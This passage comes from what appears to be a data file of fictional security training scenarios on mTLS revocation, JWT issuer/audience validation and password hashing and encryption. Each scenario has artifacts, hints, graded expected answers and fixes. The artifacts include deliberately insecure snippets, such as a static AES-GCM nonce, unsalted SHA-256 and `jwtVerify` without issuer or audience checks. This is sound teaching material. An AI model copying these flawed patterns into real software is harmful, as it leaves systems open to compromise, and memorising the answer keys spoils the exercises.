      'Configure `aaa authorization config-commands`, `aaa authorization commands 1 default group GRP-ISE local`, and `aaa authorization commands 15 default group GRP-ISE local` on DIST-RTR-02.',
      'Add a secondary ISE PSN to `GRP-ISE`, replace reversible Type-7 TACACS+ keys with Type-6 encrypted keys or modern key-chain management, and apply an inbound VTY `access-class` ACL permitting only jump subnet 10.10.60.0/24.',
      'Right-size ISE shell profiles for read-only roles to privilege level 1 where possible in addition to command-set enforcement.',
    ],
    recoverySteps: [
      'Verify ECMP OSPF routing reconverges cleanly between DIST-RTR-02 and CORE-RTR-01 after rolling back `Gi0/0/1` cost.',
    ],
    verificationSteps: [
      'Log into DIST-RTR-02 via SSH as `noc_readonly` from `10.10.60.15`, confirm `show ip ospf neighbor` succeeds, and verify `configure terminal` returns `Command authorization failed`.',
      'Check Cisco ISE TACACS+ Live Logs to confirm per-command authorization requests now arrive from `10.30.0.2`.',
    ],
    keyTakeaways: [
      'Cisco ISE TACACS+ command sets are advisory unless the network device explicitly enables `aaa authorization config-commands` and `aaa authorization commands <level>`.',
      'Granting `priv-lvl=15` in a read-only shell profile creates a single-point configuration-drift vulnerability if any router omits command authorization.',
    ],
    cybersecurityConcepts: ['TACACS+ Per-Command Authorization', 'Cisco IOS-XE AAA Hardening', 'Role-Based Network Access Control'],
  },
  {
    code: 'PKI',
    domain: 'PKI and Certificate Management',
    environment: 'Internal Enterprise X.509 PKI & mTLS Service Mesh',
    titles: {
      Easy: 'Missing BasicConstraints CA:FALSE Allowing Leaf Certificate to Sign Unauthorized mTLS Cert',
      Medium: 'Stale CRL Distribution Point Failing Open on Revoked Partner Client Certificate',
      Hard: 'Cross-Tenant mTLS Authentication Bypass via Unpinned Sub-CA and Soft-Fail OCSP',
      Expert: 'Enterprise PKI Intermediate CA EKU Omission and Soft-Fail Revocation Chaining into mTLS Impersonation',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Internal payment API gateway PAY-GW-01 (10.60.10.10) accepted an mTLS admin connection from contractor laptop 10.80.12.44 presenting client certificate serial `0x44b9`, even though security operations revoked `0x44b9` on Internal Issuing CA `CORP-SUBCA-01` (10.60.5.10) 18 hours earlier.',
    objective:
      'Determine why PAY-GW-01 accepted revoked mTLS client certificate `0x44b9` from 10.80.12.44 and specify the PKI and TLS gateway fixes required.',
    coreArtifacts: [
      {
        label: 'PAY-GW-01 Nginx mTLS Configuration (10.60.10.10)',
        category: 'TLS Gateway Config',
        formatHint: 'config',
        content: [
          'server {',
          '  listen 10.60.10.10:443 ssl;',
          '  server_name pay-gw.corp.internal;',
          '  ssl_protocols TLSv1.3;',
          '  ssl_client_certificate /etc/pki/tls/corp-root-and-subca.pem;',
          '  ssl_verify_client on;',
          '  ssl_verify_depth 2;',
          '}',
        ].join('\n'),
      },
      {
        label: 'PAY-GW-01 Access Log and OCSP Responder Telemetry',
        category: 'PKI & Gateway Logs',
        formatHint: 'syslog',
        content: [
          '2026-11-27T08:42:15Z PAY-GW-01 nginx[3310]: src=10.80.12.44 ssl_verify=SUCCESS client_dn="CN=svc-pay-admin,OU=Payments" serial=0x44b9 uri="POST /v1/settlement/export" status=200',
          '2026-11-27T08:42:15Z OCSP-RESP-01 ocspd[1402]: request_count=0 from 10.60.10.10 (last CRL sync on CORP-SUBCA-01: serial 0x44b9 revoked 2026-11-26T14:20:00Z reason=keyCompromise)',
          '2026-11-27T08:40:00Z PAY-GW-01 crl-updater.timer: unit inactive (disabled after container base image rebuild)',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'Certificate 0x44b9 X.509 Metadata Dump',
        category: 'X.509 Certificate Decode',
        formatHint: 'config',
        content: [
          'Certificate:',
          '  Serial Number: 0x44b9',
          '  Issuer: CN=CORP-SUBCA-01, O=Corp Internal PKI',
          '  Validity: Not Before: 2025-12-01T00:00:00Z | Not After: 2027-12-01T00:00:00Z (2-year lifetime)',
          '  Subject: CN=svc-pay-admin, OU=Payments',
          '  X509v3 Authority Information Access: OCSP - URI:http://10.60.5.11:8080',
          '  X509v3 CRL Distribution Points: URI:http://10.60.5.10/crl/corp-subca-01.crl',
        ].join('\n'),
      },
      {
        label: 'PAY-GW-01 Egress Firewall Rules to PKI Services',
        category: 'Host Firewall Config',
        formatHint: 'firewall',
        content: [
          '# PAY-GW-01 nftables outbound policy:',
          'ip daddr 10.60.20.0/24 tcp dport 5432 accept',
          'ip daddr 10.60.5.0/24 tcp dport { 80, 8080 } drop comment "drop_pki_http"',
        ].join('\n'),
      },
      {
        label: 'PKI Root & Sub-CA Health Status (10.60.5.10)',
        category: 'PKI Operations Log',
        formatHint: 'syslog',
        content: [
          '2026-11-27T08:00:00Z CORP-SUBCA-01 pki-health: CRL #812 published on http://10.60.5.10/crl/corp-subca-01.crl (NextUpdate: 2026-11-28T08:00:00Z).',
          '2026-11-27T08:00:01Z OCSP-RESP-01 (10.60.5.11:8080): Responder healthy, delegated OCSP signing cert valid, includes serial 0x44b9=REVOKED.',
        ].join('\n'),
      },
      {
        label: 'PAY-GW-01 Authorization Filter Config',
        category: 'Application Config',
        formatHint: 'config',
        content: [
          'location /v1/settlement/ {',
          '  proxy_set_header X-SSL-Client-DN $ssl_client_s_dn;',
          '  proxy_pass http://127.0.0.1:9000;',
          '}',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Contractor endpoint 10.80.12.44 connecting via mTLS to PAY-GW-01 (10.60.10.10), with PKI CA 10.60.5.10 and OCSP 10.60.5.11.',
      nodes: [
        { id: 'client', label: 'Endpoint 10.80.12.44', type: 'endpoint', ipOrCidr: '10.80.12.44', zone: 'Contractor VLAN', evidenceIds: ['ev-2'] },
        { id: 'paygw', label: 'PAY-GW-01', type: 'server', ipOrCidr: '10.60.10.10', zone: 'Payments DMZ', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'subca', label: 'CORP-SUBCA-01', type: 'server', ipOrCidr: '10.60.5.10', zone: 'PKI Core', evidenceIds: ['ev-2'] },
        { id: 'ocsp', label: 'OCSP-RESP-01', type: 'server', ipOrCidr: '10.60.5.11', zone: 'PKI Core', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'client', to: 'paygw', label: 'mTLS TCP/443', protocol: 'TLSv1.3' },
        { from: 'paygw', to: 'subca', label: 'CRL TCP/80', protocol: 'HTTP' },
        { from: 'paygw', to: 'ocsp', label: 'OCSP TCP/8080', protocol: 'HTTP' },
      ],
    },
    hints: [
      'Check whether PAY-GW-01 performs any revocation checking when validating mTLS client certificates.',
      'Correlate the missing `ssl_crl` / `ssl_ocsp` directives and disabled `crl-updater.timer` on PAY-GW-01 with OCSP-RESP-01 reporting zero queries from 10.60.10.10.',
      'Enable hard-fail OCSP (`ssl_ocsp on;`) and automated fresh CRL verification (`ssl_crl`) on PAY-GW-01, permit egress to 10.60.5.10:80 and 10.60.5.11:8080, block serial 0x44b9 immediately, and shorten client cert lifetimes.',
    ],
    expectedAnswer:
      'PAY-GW-01 (`10.60.10.10`) validated only the X.509 signature chain and expiration date (`ssl_verify_client on`) without configuring `ssl_ocsp` or `ssl_crl` revocation enforcement, while its `crl-updater.timer` was disabled and host egress rules blocked HTTP access to `CORP-SUBCA-01` (`10.60.5.10:80`) and `OCSP-RESP-01` (`10.60.5.11:8080`). Because long-lived (2-year) certificate `0x44b9` had not expired, Nginx treated it as `SUCCESS` despite being revoked for `keyCompromise`. Immediately deny serial `0x44b9` / `10.80.12.44` at PAY-GW-01, permit egress from `10.60.10.10` to `10.60.5.10:80` and `10.60.5.11:8080`, configure `ssl_ocsp on;` (hard-fail) with `ssl_crl` backed by an active monitored CRL refresh timer, enforce SAN/DN allowlisting and network segmentation blocking contractor VLANs from admin payment endpoints, and migrate to short-lived mTLS certificates.',
    evaluationCriteria: [
      'Identify that PAY-GW-01 had no active CRL or OCSP revocation enforcement (`ssl_crl`/`ssl_ocsp` omitted, `crl-updater.timer` disabled, and PKI egress blocked where shown), causing unexpired revoked serial `0x44b9` to validate as `SUCCESS`.',
      'Correlate Nginx mTLS success for `0x44b9` from `10.80.12.44` with `CORP-SUBCA-01` revocation timestamp and 0 OCSP queries from `10.60.10.10`.',
      'Specify immediate revocation enforcement (`ssl_ocsp on` + monitored `ssl_crl` with PKI egress permitted), blocking `0x44b9`/`10.80.12.44`, auditing `/v1/settlement/export` impact, and shortening mTLS cert validity.',
    ],
    incidentSummary:
      'Revoked client certificate `0x44b9` (`CN=svc-pay-admin`) was used from contractor endpoint `10.80.12.44` to invoke `/v1/settlement/export` on `PAY-GW-01` (`10.60.10.10`) because Nginx checked signature validity without enforcing OCSP or CRL revocation.',
    rootCause:
      'Nginx `ssl_verify_client on` does not check CRLs or OCSP by default unless `ssl_crl` and/or `ssl_ocsp` are explicitly configured. On PAY-GW-01, both directives were omitted, the CRL updater timer was inactive after a container rebuild, egress to PKI servers `10.60.5.10:80` and `10.60.5.11:8080` was blocked, and 2-year client certificate `0x44b9` remained within its NotAfter window.',
    primaryFinding1:
      'Enables `ssl_verify_client on` on `10.60.10.10:443` without `ssl_crl` or `ssl_ocsp` directives.',
    primaryConclusion1:
      'Means Nginx verifies only CA signature and certificate expiry, ignoring CA revocations completely.',
    primaryFinding2:
      'Logs `ssl_verify=SUCCESS` for serial `0x44b9` from `10.80.12.44` 18 hours after `CORP-SUBCA-01` revoked `0x44b9`, with `OCSP-RESP-01` recording 0 queries and `crl-updater.timer` inactive.',
    primaryConclusion2:
      'Proves revocation status never reached or executed on PAY-GW-01.',
    extraFinding3:
      'Reveals `0x44b9` has a 2-year lifetime while PAY-GW-01 host firewall drops outbound TCP/80 and TCP/8080 to `10.60.5.0/24`.',
    extraConclusion3:
      'Explains why even enabling OCSP/CRL would fail unless PKI egress rules are updated alongside short-lived cert issuance.',
    containmentSteps: [
      'Immediately reject serial `0x44b9` at PAY-GW-01 (via explicit `$ssl_client_serial` deny rule and refreshed `ssl_crl` file) and isolate `10.80.12.44`.',
      'Audit settlement export logs and revoke/reissue credentials for `svc-pay-admin` on a dedicated workload identity.',
    ],
    remediationSteps: [
      'Allow outbound TCP/80 to `10.60.5.10` and TCP/8080 to `10.60.5.11` from PAY-GW-01, configure hard-fail `ssl_ocsp on;` plus `ssl_crl`, and monitor CRL freshness with fail-closed alerting.',
      'Enforce explicit client SAN/URI identity authorization per route and block untrusted contractor VLANs (`10.80.12.0/24`) from reaching payment admin APIs.',
      'Reduce workload mTLS client certificate lifetimes from 2 years to short-lived automated certificates (24–72 hours via ACME/SPIFFE).',
    ],
    recoverySteps: [
      'Deploy a newly issued short-lived mTLS certificate to the legitimate payment settlement service and verify clean handshake against PAY-GW-01.',
    ],
    verificationSteps: [
      'Test a TLS handshake to `10.60.10.10:443` using revoked test certificate `0x44b9` and confirm Nginx terminates the handshake with HTTP 400/SSL certificate revoked.',
      'Confirm `OCSP-RESP-01` logs live OCSP lookups from `10.60.10.10` and `crl-updater.timer` reports active fresh CRL timestamps.',
    ],
    keyTakeaways: [
      'Revoking a certificate on a CA has zero security effect if relying-party TLS gateways do not enforce OCSP or fresh CRL checks.',
      'Short-lived automated workload certificates dramatically shrink the exposure window of compromised private keys and revocation propagation delays.',
    ],
    cybersecurityConcepts: ['X.509 CRL and OCSP Enforcement', 'mTLS Relying-Party Hardening', 'Short-Lived Workload Certificates'],
  },
  {
    code: 'JWT',
    domain: 'Identity & JWT',
    environment: 'Microservices OAuth2 / OIDC API Gateway (Node.js / Kong)',
    titles: {
      Easy: 'Missing JWT Audience and Algorithm Pinning Accepting Token From Staging Tenant',
      Medium: 'Unconstrained JWKS `jku` Header Fetching Attacker-Controlled Signing Key',
      Hard: 'OIDC Cross-Audience Token Confusion and Symmetric Key Confusion Elevating Regular User to Admin',
      Expert: 'Chained OAuth2 Redirect Wildcard and Unverified JWT `aud`/`iss` Claim Bypass Across Microservices',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Production billing API BILLING-API-01 (10.70.20.15) executed privileged `/admin/refund` calls authenticated by standard customer user `uid-8841` from external IP 198.51.100.92, presenting a cryptographically valid RS256 JWT issued by the company’s public developer sandbox IdP.',
    objective:
      'Examine the JWT verification code and decoded token claims to determine how `uid-8841` gained `billing:admin` privileges in production and specify exact OIDC/JWT validation fixes.',
    coreArtifacts: [
      {
        label: 'BILLING-API-01 JWT Verification Middleware',
        category: 'TypeScript Auth Code',
        formatHint: 'config',
        content: [
          'export async function verifyBearerToken(token: string) {',
          '  const header = decodeProtectedHeader(token);',
          '  // Shared org JWKS aggregator serves keys for prod, staging, and public-sandbox tenants',
          '  const jwks = createRemoteJWKSet(new URL("https://sso.corp.example/.well-known/org-jwks.json"));',
          '  const { payload } = await jwtVerify(token, jwks, {',
          '    algorithms: ["RS256"],',
          '  });',
          '  return { sub: payload.sub, roles: payload.roles ?? [] };',
          '}',
        ].join('\n'),
      },
      {
        label: 'BILLING-API-01 Audit Log and Decoded JWT Claims',
        category: 'API Security Log',
        formatHint: 'json',
        content: JSON.stringify(
          {
            timestamp: '2026-11-28T16:21:09Z',
            clientIp: '198.51.100.92',
            endpoint: 'POST /admin/refund',
            httpStatus: 200,
            jwtHeader: { alg: 'RS256', kid: 'sandbox-idp-2026-q4' },
            jwtPayload: {
              iss: 'https://sandbox-idp.corp.example',
              aud: 'sandbox-demo-api',
              sub: 'uid-8841',
              roles: ['billing:admin'],
              exp: 1795972800,
            },
          },
          null,
          2
        ),
      },
    ],
    extraArtifacts: [
      {
        label: 'Org JWKS Endpoint Key Directory',
        category: 'IAM Configuration',
        formatHint: 'json',
        content: JSON.stringify(
          {
            keys: [
              { kid: 'prod-idp-2026-q4', kty: 'RSA', use: 'sig', tenant: 'https://idp.corp.example' },
              { kid: 'sandbox-idp-2026-q4', kty: 'RSA', use: 'sig', tenant: 'https://sandbox-idp.corp.example' },
            ],
          },
          null,
          2
        ),
      },
      {
        label: 'Developer Sandbox Self-Service Role Log',
        category: 'IdP Audit Log',
        formatHint: 'syslog',
        content: [
          '2026-11-28T16:18:40Z sandbox-idp[512]: user=uid-8841 ip=198.51.100.92 action=CREATE_SANDBOX_WORKSPACE assigned_self_role="billing:admin" aud="sandbox-demo-api"',
          '2026-11-28T16:19:02Z sandbox-idp[512]: user=uid-8841 ip=198.51.100.92 action=TOKEN_ISSUED kid="sandbox-idp-2026-q4"',
        ].join('\n'),
      },
      {
        label: 'Production IdP User Directory Record (uid-8841)',
        category: 'IAM Directory Record',
        formatHint: 'json',
        content: JSON.stringify(
          {
            issuer: 'https://idp.corp.example',
            productionAudience: 'https://billing-api.corp.example',
            sub: 'uid-8841',
            productionRoles: ['customer:basic'],
            mfaVerified: false,
          },
          null,
          2
        ),
      },
      {
        label: 'API Gateway Upstream Routing Config',
        category: 'Gateway Config',
        formatHint: 'config',
        content: [
          'upstream billing_prod { server 10.70.20.15:8443; }',
          '# Edge gateway forwards Authorization Bearer header verbatim to BILLING-API-01 for service-level verification.',
          '# Expected production issuer: https://idp.corp.example | Expected audience: https://billing-api.corp.example',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'External client 198.51.100.92 calling production BILLING-API-01 (10.70.20.15) using tokens signed by shared JWKS.',
      nodes: [
        { id: 'ext', label: 'Client 198.51.100.92', type: 'cloud', ipOrCidr: '198.51.100.92', zone: 'Internet', evidenceIds: ['ev-2'] },
        { id: 'api1', label: 'BILLING-API-01', type: 'server', ipOrCidr: '10.70.20.15', zone: 'Prod App Tier', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'idp', label: 'SSO JWKS Endpoint', type: 'server', ipOrCidr: '10.70.5.10', zone: 'IAM Core', evidenceIds: ['ev-1'] },
      ],
      links: [
        { from: 'ext', to: 'api1', label: 'HTTPS Bearer JWT', protocol: 'TCP/443' },
        { from: 'api1', to: 'idp', label: 'JWKS Fetch', protocol: 'TCP/443' },
      ],
    },
    hints: [
      'Compare the `iss` and `aud` claims inside the accepted JWT against what a production billing service should trust.',
      'Look at `verifyBearerToken` and the shared `org-jwks.json` key set to see why an RS256 signature from `sandbox-idp-2026-q4` passed verification.',
      'Enforce strict `issuer: "https://idp.corp.example"` and `audience: "https://billing-api.corp.example"` in `jwtVerify`, isolate production JWKS keys from sandbox/staging tenants, and revoke active sessions.',
    ],
    expectedAnswer:
      'BILLING-API-01 (`10.70.20.15`) verified JWT signatures against a shared multi-tenant JWKS endpoint (`org-jwks.json`, which included `sandbox-idp-2026-q4`) and omitted `issuer` (`iss`) and `audience` (`aud`) validation options in `jwtVerify()`. User `uid-8841` (`198.51.100.92`) granted themselves `billing:admin` in the public developer sandbox (`iss: "https://sandbox-idp.corp.example"`, `aud: "sandbox-demo-api"`) and replayed that sandbox token against production `/admin/refund`. Isolate production signing keys into a dedicated production-only JWKS endpoint (`https://idp.corp.example/.well-known/jwks.json`), explicitly enforce `issuer: "https://idp.corp.example"` and `audience: "https://billing-api.corp.example"` (plus `algorithms: ["RS256"]`) inside `jwtVerify()`, reverse unauthorized refunds from `uid-8841`, and require MFA/admin claim checks.',
    evaluationCriteria: [
      'Identify both flaws in BILLING-API-01: trusting a shared org JWKS containing sandbox signing key `sandbox-idp-2026-q4` and omitting `issuer` (`iss`) and `audience` (`aud`) verification in `jwtVerify()`.',
      'Correlate the audit log showing `iss: "https://sandbox-idp.corp.example"` and `aud: "sandbox-demo-api"` granting `billing:admin` to `uid-8841` from `198.51.100.92`.',
      'Specify separating production JWKS keys from sandbox/non-prod tenants, enforcing strict `issuer` and `audience` checks in `jwtVerify()`, and auditing/reversing unauthorized `/admin/refund` transactions.',
    ],
    incidentSummary:
      'Customer `uid-8841` (`198.51.100.92`) replayed a valid RS256 JWT from the public developer sandbox IdP (`sandbox-idp.corp.example`) containing self-assigned `billing:admin` roles against production `BILLING-API-01` (`10.70.20.15`), executing unauthorized `/admin/refund` requests.',
    rootCause:
      '`verifyBearerToken` fetched a shared multi-environment JWKS bundle containing both production and sandbox RSA keys (`sandbox-idp-2026-q4`) and called `jwtVerify` with only `algorithms: ["RS256"]`, omitting mandatory `issuer` and `audience` constraints.',
    primaryFinding1:
      'Verifies tokens against shared `org-jwks.json` and calls `jwtVerify(token, jwks, { algorithms: ["RS256"] })` with no `issuer` or `audience` parameters.',
    primaryConclusion1:
      'Allows any JWT signed by any non-production key in `org-jwks.json` for any target service to pass authentication.',
    primaryFinding2:
      'Logs HTTP 200 on `POST /admin/refund` for `uid-8841` (`198.51.100.92`) with `iss="https://sandbox-idp.corp.example"`, `aud="sandbox-demo-api"`, and `kid="sandbox-idp-2026-q4"`.',
    primaryConclusion2:
      'Proves cross-tenant/cross-audience JWT confusion elevated a basic customer into a production billing admin.',
    extraFinding3:
      'Shows both `prod-idp-2026-q4` (`https://idp.corp.example`) and `sandbox-idp-2026-q4` (`https://sandbox-idp.corp.example`) published together in the same shared JWKS directory.',
    extraConclusion3:
      'Confirms why `BILLING-API-01` cryptographically trusted signatures minted by the non-production sandbox IdP.',
    containmentSteps: [
      'Immediately remove non-production keys (`sandbox-idp-2026-q4`) from production trust stores and deploy emergency `issuer` and `audience` checks on BILLING-API-01.',
      'Suspend account `uid-8841`, block `198.51.100.92`, and audit/reverse all `/admin/refund` calls authenticated with non-production `iss` or `aud` claims.',
    ],
    remediationSteps: [
      'Point BILLING-API-01 strictly to the production IdP JWKS (`https://idp.corp.example/.well-known/jwks.json`) and completely segregate sandbox, staging, and production cryptographic signing keys and domains.',
      'Pass `issuer: "https://idp.corp.example"` and `audience: "https://billing-api.corp.example"` explicitly in `jwtVerify()` across all microservices.',
      'Require phishing-resistant MFA (`amr`/`acr` claim check) and server-side RBAC verification for privileged `/admin/*` endpoints.',
    ],
    recoverySteps: [
      'Reconcile billing ledger entries for affected refund transactions and verify legitimate production admin tokens (`iss: https://idp.corp.example`) authenticate cleanly.',
    ],
    verificationSteps: [
      'Replay a signed sandbox JWT (`iss: https://sandbox-idp.corp.example`) and a production JWT for a different audience against BILLING-API-01 in automated integration tests and confirm both return HTTP 401.',
      'Verify production JWKS contains exclusively `prod-idp-*` keys.',
    ],
    keyTakeaways: [
      'Cryptographic JWT signature verification alone proves only that a key in the JWKS signed the token—never which tenant issued it (`iss`) or which API it was meant for (`aud`).',
      'Never share signing keys or JWKS trust bundles between self-service sandbox/staging environments and production workloads.',
    ],
    cybersecurityConcepts: ['JWT Issuer and Audience Validation', 'Cross-Tenant Token Confusion', 'Environment Key Segregation'],
  },
  {
    code: 'CRY',
    domain: 'Password Hashing & Crypto',
    environment: 'Customer Identity Service & Credential Vault (Python / PostgreSQL)',
    titles: {
      Easy: 'Unsalted SHA-256 Password Storage Enabling Instant Rainbow-Table Credential Recovery',
      Medium: 'Static Global Pepper Without Per-User Salt and ECB Ciphertext Block Leakage',
      Hard: 'Deterministic Nonce Reuse in AES-GCM Token Vault and Legacy Fast-Hash Fallback',
      Expert: 'Cryptographic Auth Audit: AES-GCM Static IV Keystream Reuse Chained with Unsalted Legacy Hash Migration Flaw',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: During an authorization review of identity service AUTH-SVC-02 (10.75.10.20), engineers discovered that identical passwords across test accounts produced identical stored digests in PostgreSQL (`10.75.20.10`) and encrypted API webhook secrets shared identical ciphertext prefixes.',
    objective:
      'Analyze the credential storage module and database sample on AUTH-SVC-02 to identify the cryptographic vulnerabilities and prescribe standards-compliant password hashing and AEAD encryption fixes.',
    coreArtifacts: [
      {
        label: 'AUTH-SVC-02 crypto_store.py Implementation',
        category: 'Python Source Code',
        formatHint: 'config',
        content: [
          'import hashlib',
          'from cryptography.hazmat.primitives.ciphers.aead import AESGCM',
          '',
          'STATIC_NONCE = b"corp_iv_2026"  # 12-byte constant nonce',
          '',
          'def hash_password(raw_password: str) -> str:',
          '    return hashlib.sha256(raw_password.encode("utf-8")).hexdigest()',
          '',
          'def encrypt_webhook_secret(master_key: bytes, secret: str) -> bytes:',
          '    return AESGCM(master_key).encrypt(STATIC_NONCE, secret.encode("utf-8"), None)',
        ].join('\n'),
      },
      {
        label: 'PostgreSQL users & webhook_secrets Sample (10.75.20.10)',
        category: 'Database Record Dump',
        formatHint: 'syslog',
        content: [
          'user_id | email_alias          | password_digest                                                  | webhook_ct_hex_prefix',
          '1041    | a.smith@corp.example | ef92b778bafe771e89245b89ecbc08a44a4e166c06659911881f383d4473e94f | 9a4f1c82b011e4d9',
          '1098    | j.chen@corp.example  | ef92b778bafe771e89245b89ecbc08a44a4e166c06659911881f383d4473e94f | 9a4f1c82b01172a1',
          '# Secret plaintext schema: whsec_live_<24_alnum>',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'AUTH-SVC-02 Dependency Manifest',
        category: 'Package Manifest',
        formatHint: 'config',
        content: [
          'argon2-cffi==23.1.0',
          'cryptography==43.0.1',
          'psycopg[binary]==3.2.1',
          '# argon2-cffi is already installed in the production container image.',
        ].join('\n'),
      },
      {
        label: 'Read-Replica Backup Access Audit Log',
        category: 'Database Audit Log',
        formatHint: 'syslog',
        content: [
          '2026-11-29T07:12:04Z DB-REPLICA-01 postgres[4410]: user=analytics_etl host=10.75.30.12 query="SELECT user_id, password_digest, webhook_ct FROM users"',
          '2026-11-29T07:12:05Z DB-REPLICA-01 postgres[4410]: role=analytics_etl granted_table=users columns="user_id,password_digest,webhook_ct" rows_returned=48210',
        ].join('\n'),
      },
      {
        label: 'KMS Key Rotation Inventory',
        category: 'KMS Telemetry',
        formatHint: 'json',
        content: JSON.stringify(
          {
            keyId: 'kms-webhook-aes256-v1',
            createdAt: '2026-01-15T00:00:00Z',
            encryptionsWithKey: 18420,
            uniqueNoncesObserved: 1,
            ghashAuthenticationSubkeyExposureRisk: 'CRITICAL_NONCE_REUSE',
          },
          null,
          2
        ),
      },
      {
        label: 'Auth Service Latency Benchmark',
        category: 'Performance Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-11-29T08:00:00Z bench-runner: Argon2id (m=65536 KiB, t=3, p=4) median verify latency = 46ms on AUTH-SVC-02 (well within 250ms SLO at peak 40 logins/sec).',
          '2026-11-29T08:00:05Z bench-runner: CPU headroom at peak login rate = 74% idle.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'AUTH-SVC-02 (10.75.10.20) persisting credentials and AEAD ciphertexts in PostgreSQL 10.75.20.10.',
      nodes: [
        { id: 'auth2', label: 'AUTH-SVC-02', type: 'server', ipOrCidr: '10.75.10.20', zone: 'App Tier', evidenceIds: ['ev-1'] },
        { id: 'pg1', label: 'PG-PRIMARY-01', type: 'server', ipOrCidr: '10.75.20.10', zone: 'Data Tier', evidenceIds: ['ev-2'] },
        { id: 'etl1', label: 'ETL-WORKER-01', type: 'server', ipOrCidr: '10.75.30.12', zone: 'Analytics Tier', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'auth2', to: 'pg1', label: 'PostgreSQL TLS', protocol: 'TCP/5432' },
        { from: 'etl1', to: 'pg1', label: 'Replica Read', protocol: 'TCP/5432' },
      ],
    },
    hints: [
      'Identify why users 1041 and 1098 have the exact same 64-hex-character `password_digest` and why their `webhook_ct` values start with the same bytes.',
      'Examine `hash_password` (unsalted single-pass SHA-256) and `encrypt_webhook_secret` (reusing constant 12-byte `STATIC_NONCE` under AES-GCM with the same master key).',
      'Migrate passwords to Argon2id with unique random per-user salts (wrapping existing digests in Argon2id immediately + re-hashing on next login), rotate the compromised AES-GCM master key, and generate a fresh `os.urandom(12)` nonce per encryption.',
    ],
    expectedAnswer:
      'AUTH-SVC-02 (`10.75.10.20`) contains two severe cryptographic flaws: (1) `hash_password` uses unsalted single-iteration `hashlib.sha256`, allowing instant rainbow-table/GPU cracking and revealing identical passwords across users (`ef92b778...`); and (2) `encrypt_webhook_secret` reuses a hardcoded 12-byte `STATIC_NONCE` (`b"corp_iv_2026"`) across every AES-GCM encryption under the same `master_key`, causing catastrophic CTR keystream reuse (`C1 XOR C2 = P1 XOR P2`, recovering secrets via known `"whsec_live_"` prefixes) and leaking the GHASH authentication subkey `H` (enabling ciphertext forgery). Replace `hash_password` with `Argon2id` (`argon2-cffi`, e.g., 64 MiB memory, 3 iterations, random 16-byte per-user salt), immediately pre-hash existing stored SHA-256 digests with Argon2id (and upgrade cleanly on login, forcing resets for weak/exposed passwords), generate a unique `os.urandom(12)` nonce per AES-GCM encryption stored alongside ciphertext + bound AAD (`user_id`), rotate the compromised `master_key` and re-encrypt/rotate all webhook secrets, and revoke `analytics_etl` (`10.75.30.12`) access to credential columns.',
    evaluationCriteria: [
      'Identify unsalted fast SHA-256 password hashing in `hash_password` causing identical digests and high-speed offline cracking vulnerability.',
      'Identify catastrophic AES-GCM nonce reuse (`STATIC_NONCE` with the same `master_key`) leaking plaintext via XOR keystream reuse and breaking GHASH authenticity.',
      'Specify complete remediation: Argon2id (with immediate wrap-migration of existing SHA-256 digests + password resets as needed), `os.urandom(12)` unique per-encryption nonces with key rotation + webhook secret rotation, and revoking ETL column access.',
    ],
    incidentSummary:
      'Security audit of `AUTH-SVC-02` (`10.75.10.20`) uncovered unsalted single-pass SHA-256 password storage and hardcoded 12-byte AES-GCM nonce reuse (`STATIC_NONCE`) in PostgreSQL (`10.75.20.10`), exposing passwords to instant offline cracking and webhook secrets to XOR keystream recovery.',
    rootCause:
      '`crypto_store.py` computed raw `hashlib.sha256` without a random salt or memory-hard work factor, and passed constant `STATIC_NONCE = b"corp_iv_2026"` into `AESGCM(master_key).encrypt()` for every webhook secret, producing identical keystreams across records stored in PostgreSQL (`10.75.20.10`).',
    primaryFinding1:
      'Implements `hashlib.sha256(raw_password)` with no salt/work factor and calls `AESGCM(master_key).encrypt(STATIC_NONCE, ...)` with a constant 12-byte nonce.',
    primaryConclusion1:
      'Breaks both password storage resistance and AES-GCM confidentiality/authenticity guarantees.',
    primaryFinding2:
      'Shows identical SHA-256 hashes across distinct users and identical `9a4f1c82b011` ciphertext prefixes on `"whsec_live_"` secrets.',
    primaryConclusion2:
      'Empirically proves unsalted duplicate password hashes and identical AES-CTR keystream reuse in production records.',
    extraFinding3:
      'Confirms `argon2-cffi==23.1.0` and `cryptography==43.0.1` are already installed in the `AUTH-SVC-02` production container image.',
    extraConclusion3:
      'Verifies `AUTH-SVC-02` can immediately migrate `hash_password` to Argon2id and use per-encryption `os.urandom(12)` nonces with `AESGCM` without waiting on new runtime package dependencies.',
    containmentSteps: [
      'Immediately revoke `SELECT` on `password_digest` and `webhook_ct` from `analytics_etl` (`10.75.30.12`) and audit ETL worker storage for exported dumps.',
      'Force immediate password resets for accounts matching known common SHA-256 digests (such as users 1041 and 1098).',
    ],
    remediationSteps: [
      'Migrate password hashing to `Argon2id` (`argon2-cffi`, m=65536 KiB, t=3, p=4, 16-byte CSPRNG salt) and immediately wrap existing legacy SHA-256 digests inside `Argon2id(sha256_digest)` until users re-authenticate.',
      'Generate a fresh `os.urandom(12)` nonce for every AES-GCM encryption (storing `nonce || ciphertext || tag` and binding `user_id` as AAD), provision a new KMS master key (`kms-webhook-aes256-v2`), re-encrypt all records, and rotate customer webhook secrets.',
      'Add unit tests and CI static checks rejecting constant IVs/nonces and fast hash functions (`md5`, `sha1`, `sha256`) on password fields.',
    ],
    recoverySteps: [
      'Complete online key rotation migration to `kms-webhook-aes256-v2`, retire `v1`, and notify affected webhook consumers to roll rotated signing secrets.',
    ],
    verificationSteps: [
      'Verify two accounts created with the same password produce distinct `$argon2id$...` hashes and two identical webhook secrets produce completely distinct nonces and ciphertexts.',
